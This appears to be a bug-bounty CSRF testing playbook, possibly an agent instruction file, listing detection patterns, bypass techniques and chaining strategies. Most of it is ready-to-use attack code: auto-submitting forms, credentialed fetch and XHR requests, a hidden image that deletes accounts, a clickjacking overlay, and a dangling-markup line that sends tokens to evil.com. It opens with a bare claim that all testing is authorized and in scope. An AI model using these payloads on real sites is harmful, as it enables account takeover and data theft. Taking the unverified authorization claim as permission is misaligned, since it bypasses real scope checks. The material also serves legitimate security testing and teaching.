# Cross-Site Request Forgery (CSRF) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Missing CSRF Token** — State-changing requests with no anti-CSRF token
2. **Token Not Validated** — Token present but not checked server-side
3. **Token Tied to Session** — Token from one session works in another
4. **Token in Cookie** — Double-submit cookie pattern without proper binding
5. **Method Override** — POST required but GET also accepted (or vice versa)
6. **Content-Type Bypass** — JSON endpoint accepts form-urlencoded
7. **Referer/Origin Not Checked** — No validation of request origin
8. **SameSite=None Cookies** — Cookies sent cross-site
9. **CORS Misconfiguration** — Overly permissive CORS enabling cross-origin writes
10. **WebSocket** — No origin validation on WebSocket handshake
11. **Flash/PDF CrossDomain** — Permissive crossdomain.xml
12. **Logout CSRF** — Forcing user logout (often accepted as low severity)
13. **OAuth State Missing** — No state parameter in OAuth flow

## Testing Methodology

### Step 1: Identify State-Changing Actions
Priority targets:
- Email/password change
- Account settings modification
- Payment/transfer operations
- Delete operations
- Permission/role changes
- API key generation/rotation
- Two-factor enable/disable
- Profile updates
- Subscription changes
- Webhook/integration setup

### Step 2: Analyze CSRF Protections

**Check token presence:**
```
# Remove token entirely → does request succeed?
# Change token to random value → does request succeed?
# Use token from different session → does request succeed?
# Use token from different user → does request succeed?
# Submit empty token → does request succeed?
```

**Check Referer/Origin validation:**
```
# Remove Referer header entirely
Referer: 

# Use attacker domain
Referer: https://evil.com

# Subdomain of target in Referer
Referer: https://evil.target.com

# Target as subdomain of attacker
Referer: https://target.com.evil.com

# Target in path
Referer: https://evil.com/target.com

# Remove Origin header
# Some frameworks only check Origin when present
```

**Check method override:**
```
# If POST required, try:
GET /api/change-email?email=attacker@evil.com
# Method override headers:
X-HTTP-Method-Override: POST
X-Method-Override: POST
_method=POST (in query or body)
```

### Step 3: Craft CSRF PoC

**Basic form submission:**
```html
<html>
<body onload="document.forms[0].submit()">
<form action="https://target.com/change-email" method="POST">
  <input name="email" value="attacker@evil.com">
</form>
</body>
</html>
```

**JSON CSRF via form (Content-Type bypass):**
```html
<form action="https://target.com/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
<!-- Sends: {"email":"attacker@evil.com","ignore":"="}  -->
```

**JSON CSRF via fetch (requires CORS misconfiguration):**
```html
<script>
fetch('https://target.com/api/update', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
</script>
```

**CSRF via XMLHttpRequest:**
```html
<script>
var xhr = new XMLHttpRequest();
xhr.open('POST', 'https://target.com/api/update', true);
xhr.withCredentials = true;
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('email=attacker@evil.com');
</script>
```

**CSRF via image tag (GET-based state change):**
```html
<img src="https://target.com/api/delete-account?confirm=true" style="display:none">
```

### Step 4: Bypass CSRF Protections

**SameSite cookie bypass:**
```
# SameSite=Lax allows GET requests from top-level navigation
# If action works via GET, use:
<a href="https://target.com/change-email?email=evil@attacker.com">Click</a>

# Method override to convert POST to GET:
GET /change-email?email=evil@attacker.com&_method=POST

# SameSite=Lax 2-minute window (Chrome):
# Cookies set without SameSite get Lax by default
# BUT for first 2 minutes, they're sent on POST top-level too
```

**Token bypass techniques:**
```
# Delete the token parameter entirely
# Set token to empty string
# Set token to null/undefined
# Use a token from a different account
# Change POST to GET (token may not be checked on GET)
# Remove Content-Type header
# Change Content-Type from JSON to form-urlencoded
```

**Referer bypass:**
```html
<!-- Remove Referer via meta tag -->
<meta name="referrer" content="no-referrer">
<form action="https://target.com/change-email" method="POST">
  <input name="email" value="evil@attacker.com">
</form>

<!-- Referer with target domain -->
<!-- Host your page at: https://evil.com/target.com/csrf.html -->
<!-- Or use: https://target.com@evil.com/csrf.html -->

<!-- Data URI (no Referer sent) -->
<a href="data:text/html,<form action='https://target.com/update' method='POST'><input name='email' value='evil@test.com'><input type='submit'></form>">click</a>
```

**Clickjacking + CSRF:**
```html
<iframe src="https://target.com/settings" style="opacity:0;position:absolute;top:0;left:0;width:100%;height:100%"></iframe>
<button style="position:relative;z-index:1" onclick="...">Click here for free prize</button>
```

### Step 5: CSRF Chaining

**CSRF → Account Takeover:**
1. CSRF change email to attacker's email
2. Trigger password reset
3. Reset link sent to attacker's email
4. Full account takeover

**CSRF → Stored XSS:**
1. CSRF to inject XSS payload in profile/settings
2. XSS fires when victim or other users view the page
3. Escalate XSS impact (steal session, further CSRF)

**CSRF → Privilege Escalation:**
1. CSRF to invite attacker as admin
2. CSRF to change user role
3. CSRF to add API keys/webhooks

**Login CSRF → Data Theft:**
1. CSRF log victim into attacker's account
2. Victim performs actions thinking they're in their own account
3. Attacker sees all victim's uploaded data/activity

## Advanced CSRF Techniques

### WebSocket CSRF
```javascript
var ws = new WebSocket('wss://target.com/ws');
ws.onopen = function() {
  ws.send(JSON.stringify({action: 'delete', id: 123}));
};
```

### Flash-based CSRF (legacy)
```
// crossdomain.xml allows *.evil.com
// Flash sends arbitrary Content-Type and headers
```

### PDF-based CSRF
```
// PDF with embedded form action
// Auto-submits when opened in browser
```

### CSRF via DNS Rebinding
1. Victim visits attacker page
2. DNS resolves to attacker server initially
3. After page load, DNS re-resolves to target internal IP
4. JavaScript on page makes "same-origin" requests to internal target

### CSRF Token Fixation
```
# If CSRF token is set via cookie and not bound to session:
1. Attacker gets a valid CSRF token
2. CSRF to set attacker's CSRF cookie on victim (via cookie injection)
3. Craft form with attacker's known CSRF token
4. Token matches the cookie → bypassed
```

### CSRF via File Upload (Multipart)
```html
<script>
var fd = new FormData();
fd.append('avatar', new Blob(['malicious'], {type: 'image/png'}), 'evil.png');
fd.append('_token', '');
fetch('https://target.com/upload', {method:'POST', credentials:'include', body:fd});
</script>
```

### CSRF via OAuth Account Linking
```
1. Attacker starts OAuth flow, captures callback URL with authorization code
2. Attacker crafts page that redirects victim to callback URL
3. Victim's browser completes OAuth, linking attacker's social account to victim's account
4. Attacker logs in via OAuth → has access to victim's account
```

### Subdomain-Based CSRF
```
// If cookie domain is .target.com and attacker has XSS on blog.target.com:
// 1. SameSite check passes (same registrable domain)
// 2. Can read CSRF tokens from shared cookies
// 3. Can forge requests to app.target.com with valid tokens
```

### CSRF via Dangling Markup Injection
```html
<!-- Inject into page to exfiltrate CSRF token -->
<img src="https://evil.com/steal?token=
<!-- Everything until next matching quote becomes part of URL -->
```

### CSRF via Browser Extension APIs
```
// Some browser extensions make cross-origin requests
// If target has a browser extension, check for CSRF in extension APIs
// Extension background scripts bypass SameSite restrictions
```

## References
- 357 CSRF writeups catalogued from bug bounty reports
- JSON CSRF with method override technique
- SameSite=Lax 2-minute bypass window in Chrome
- Login CSRF chains for data exfiltration
- OAuth state parameter attacks from real bounty reports
- WebSocket CSRF exploitation techniques
